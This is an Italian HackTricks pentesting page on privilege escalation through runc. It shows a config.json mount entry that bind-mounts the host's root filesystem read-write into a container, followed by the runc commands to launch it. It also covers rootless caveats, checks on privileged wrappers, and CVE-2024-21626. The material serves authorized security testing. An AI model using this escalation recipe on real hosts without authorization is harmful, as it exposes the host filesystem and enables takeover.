# <span class="translation-source-anchor" id="runc-privilege-escalation"></span>Escalation dei privilegi con RunC

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="basic-information"></span>Informazioni di base

Per saperne di più su **runc** , consulta la pagina seguente:

{{#ref}}
../../network-services-pentesting/2375-pentesting-docker.md
{{#endref}}

## PE

Se `runc` è disponibile per un processo con privilegi root sull'host, puoi usare un bundle OCI la cui configurazione dei mount esegue un bind mount ricorsivo di `/` dell'host in `/` all'interno del container, esponendo il filesystem dell'host in quello spazio dei nomi dei mount.<sup>[[1]](#references)[[2]](#references)[[3]](#references)</sup>

```bash
runc -help #Get help and see if runc is intalled
runc spec #This will create the config.json file in your current folder

Inside the "mounts" section of the create config.json add the following lines:
{
    "type": "bind",
    "source": "/",
    "destination": "/",
    "options": [
        "rbind",
        "rw",
        "rprivate"
    ]
},

#Once you have modified the config.json file, create the folder rootfs in the same directory
mkdir rootfs

# Finally, start the container
# The root folder is the one from the host
runc run demo
```

> [!CAUTION]
> Il flusso di lavoro documentato di `runc run` presuppone privilegi root: gli esempi di runc stessi lo indicano come «esecuzione come root». Un utente senza privilegi ha bisogno di una configurazione rootless, come `runc spec --rootless`, e la documentazione di runc specifica che per questa modalità devono essere abilitati gli spazi dei nomi utente.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="privileged-wrappers-and-runtime-versions"></span>Wrapper con privilegi e versioni del runtime

Un wrapper con privilegi che accetta un bundle OCI controllato dal chiamante può esporre file dell'host se consente bind mount non sicuri. Verifica se il wrapper risolve i percorsi relativi e i collegamenti simbolici prima di convalidare le origini e le destinazioni dei mount e se limita `process.cwd`. Una regola sudo o un `config.json` scrivibile, da soli, non dimostrano che il wrapper accetterà il bundle o lo eseguirà con privilegi sull'host.

Separatamente, [CVE-2024-21626](https://github.com/opencontainers/runc/security/advisories/GHSA-xr7r-f8xq-vfvv) ha interessato le versioni upstream di `runc` dalla `1.0.0-rc93` alla `1.1.11`; la `1.1.12` include la correzione upstream. Descrittori di file trapelati e una convalida insufficiente della directory di lavoro potevano collocare un processo del container al di fuori della sua root durante determinati flussi di lavoro `runc run` o `runc exec`. I numeri dei descrittori di file dipendono dall'invocazione e una stringa di versione non dimostra la possibilità di sfruttamento se un fornitore ha retroportato le correzioni o se il chiamante non può influenzare un'invocazione del runtime con privilegi.

## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [runc: strumento CLI per avviare ed eseguire container](https://github.com/opencontainers/runc#using-runc)
- [2] [Specifiche OCI del runtime: mount](https://github.com/opencontainers/runtime-spec/blob/main/config.md#mounts)
- [3] [Sottoalberi condivisi](https://docs.kernel.org/filesystems/sharedsubtree.html)

{{#include ../../banners/hacktricks-training.md}}
